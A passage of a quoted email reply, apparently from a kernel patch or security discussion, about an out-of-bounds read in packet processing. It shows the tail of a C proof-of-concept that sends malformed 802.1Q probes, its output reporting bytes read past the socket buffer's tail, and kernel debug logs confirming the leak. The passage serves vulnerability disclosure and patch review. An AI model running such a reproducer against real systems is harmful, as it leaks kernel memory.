> >         printf("[%c] %d/%d probes leaked a byte from past the end of
> > the packet\n",
> >               hit ? '+' : '-', hit, ROUNDS);
> >         return !hit;
> > }
> > ```
> > 
> > My run output of your attached patch:
> > ```log
> > [*] sending 64 18-byte 802.1Q probes with no IPv6 header
> >     rule 0x01 fired 25/64: kernel read byte 0x01 past skb tail
> >     rule 0x02 fired 2/64: kernel read byte 0x02 past skb tail
> >     rule 0x03 fired 1/64: kernel read byte 0x03 past skb tail
> >     rule 0x74 fired 1/64: kernel read byte 0x74 past skb tail
> > ...
> > ```
> > 
> > I also confirmed the same result after inserting some debug to the kernel.
> > 
> > ```log
> > [    4.041624] DBG_OOB head=ffff888021df96c0 nh=20 tail=20 end=384
> > byte=0x00 ptr16_23(head+544)=0xdf
> > [    4.061809] DBG_OOB head=ffff888021df9a00 nh=20 tail=20 end=384
> > byte=0x00 ptr16_23(head+544)=0xdf
> > [    4.081970] DBG_OOB head=ffff888021df63c0 nh=20 tail=20 end=384
> > byte=0x00 ptr16_23(head+544)=0xdf
> > [    4.102192] DBG_OOB head=ffff888021df6080 nh=20 tail=20 end=384
> > byte=0x00 ptr16_23(head+544)=0xdf
> > [    4.122357] DBG_OOB head=ffff888021de5a00 nh=20 tail=20 end=384
> > byte=0x01 ptr16_23(head+544)=0xde
> > ...
> > ```
> > 
